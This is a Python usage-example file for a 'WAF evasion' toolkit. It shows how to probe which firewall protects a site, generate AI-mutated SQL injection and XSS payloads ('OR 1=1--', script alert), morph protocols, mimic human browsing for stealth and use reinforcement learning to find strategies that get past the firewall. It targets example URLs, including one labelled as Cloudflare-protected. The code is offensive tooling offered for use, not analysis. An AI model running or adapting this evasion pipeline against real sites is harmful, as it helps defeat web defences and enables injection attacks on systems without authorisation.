"""
Revolutionary WAF Evasion - Usage Examples

Demonstrates how to use the revolutionary orchestrator and components.

Author: V-8 Security Research Team
"""

import asyncio
import httpx
from src.core.evasion import (
    RevolutionaryOrchestrator,
    OrchestrationConfig,
    WAFProber,
    AIPayloadEngine,
    VulnerabilityType,
    TrafficMimicryEngine,
    ProtocolMorpher,
    Protocol,
    RLOptimizer,
    State,
    Action
)


async def example_1_basic_orchestrated_scan():
    """Example 1: Basic orchestrated scan with all features."""
    print("\n=== Example 1: Basic Orchestrated Scan ===\n")
    
    async with httpx.AsyncClient() as client:
        # Create orchestrator
        orchestrator = RevolutionaryOrchestrator(client)
        await orchestrator.initialize()
        
        # Execute scan
        result = await orchestrator.execute_scan(
            url="https://example.com/search",
            payload="' OR 1=1--",
            vuln_type="sqli"
        )
        
        print(f"Status: {result.status_code}")
        print(f"WAF Detected: {result.waf_type}")
        print(f"Strategy Used: {result.evasion_strategy}")
        print(f"Success: {result.success}")


async def example_2_custom_configuration():
    """Example 2: Custom orchestration configuration."""
    print("\n=== Example 2: Custom Configuration ===\n")
    
    # Create custom config
    config = OrchestrationConfig(
        enable_waf_prober=True,
        enable_ai_payloads=True,
        enable_traffic_mimicry=True,
        enable_protocol_morphing=True,
        enable_rl_optimization=True,
        enable_djad=False,  # Disable expensive DJAD
        enable_ip_rotation=False  # No proxies available
    )
    
    async with httpx.AsyncClient() as client:
        orchestrator = RevolutionaryOrchestrator(client, config=config)
        await orchestrator.initialize()
        
        result = await orchestrator.execute_scan(
            url="https://cloudflare-protected.com",
            payload="<script>alert(1)</script>",
            vuln_type="xss"
        )
        
        print(f"Evasion Strategy: {result.evasion_strategy}")
        print(f"Protocol: {result.protocol_used}")


async def example_3_individual_component_usage():
    """Example 3: Using individual components."""
    print("\n=== Example 3: Individual Components ===\n")
    
    async with httpx.AsyncClient() as client:
        # 1. WAF Prober
        waf_prober = WAFProber(client)
        probe_result = await waf_prober.probe("https://example.com")
        print(f"WAF Detected: {probe_result.waf_detected}")
        print(f"WAF Type: {probe_result.waf_type}")
        print(f"Confidence: {probe_result.confidence:.0%}")
        
        # 2. AI Payload Engine
        ai_engine = AIPayloadEngine()
        await ai_engine.initialize()
        
        generation = await ai_engine.generate(
            base_payload="' OR 1=1--",
            vuln_type=VulnerabilityType.SQLI,
            context={'waf_type': 'cloudflare'}
        )
        
        print(f"\nAI Generated {len(generation.payloads)} payloads:")
        for i, payload in enumerate(generation.get_top_n(3), 1):
            print(f"  {i}. {payload}")
        
        # 3. Protocol Morpher
        morpher = ProtocolMorpher(client)
        morph_result = await morpher.morph_and_send(
            url="https://example.com",
            payload="test",
            target_protocol=Protocol.HTTP_2
        )
        
        print(f"\nProtocol Used: {morph_result.protocol_used.value}")
        print(f"Status: {morph_result.status_code}")


async def example_4_rl_learning():
    """Example 4: Reinforcement Learning in action."""
    print("\n=== Example 4: RL Learning ===\n")
    
    optimizer = RLOptimizer()
    
    # Simulate learning
    for i in range(5):
        # Define state
        state = State(
            waf_type="cloudflare",
            payload_type="sqli",
            previous_success_rate=i * 0.2
        )
        
        # Choose action
        action = optimizer.choose_action(state)
        print(f"Iteration {i+1}: Chose {action.value}")
        
        # Simulate reward (success increases over time)
        reward = 10.0 if i >= 3 else -1.0
        
        # Update Q-values
        next_state = State(
            waf_type="cloudflare",
            payload_type="sqli",
            previous_success_rate=(i + 1) * 0.2
        )
        
        optimizer.update(state, action, reward, next_state)
    
    # Show learning progress
    stats = optimizer.get_stats()
    print(f"\nLearning Stats:")
    print(f"  Total Updates: {stats['total_updates']}")
    print(f"  Current Epsilon: {stats['current_epsilon']:.2f}")
    print(f"  Explorations: {stats['explorations']}")
    print(f"  Exploitations: {stats['exploitations']}")


async def example_5_traffic_mimicry():
    """Example 5: Traffic mimicry for stealth."""
    print("\n=== Example 5: Traffic Mimicry ===\n")
    
    async with httpx.AsyncClient() as client:
        mimicry = TrafficMimicryEngine(client)
        
        # Simulate full human session
        result = await mimicry.simulate_session(
            target_url="https://example.com",
            payload="' OR 1=1--",
            attack_param="search"
        )
        
        print(f"Session Result: {result.get('status', 0)}")
        print(f"Content Length: {len(result.get('content', ''))}")


async def main():
    """Run all examples."""
    print("="*60)
    print(" Revolutionary WAF Evasion System - Examples")
    print("="*60)
    
    # Run examples
    await example_1_basic_orchestrated_scan()
    await example_2_custom_configuration()
    await example_3_individual_component_usage()
    await example_4_rl_learning()
    await example_5_traffic_mimicry()
    
    print("\n" + "="*60)
    print(" All examples completed!")
    print("="*60)


if __name__ == "__main__":
    asyncio.run(main())
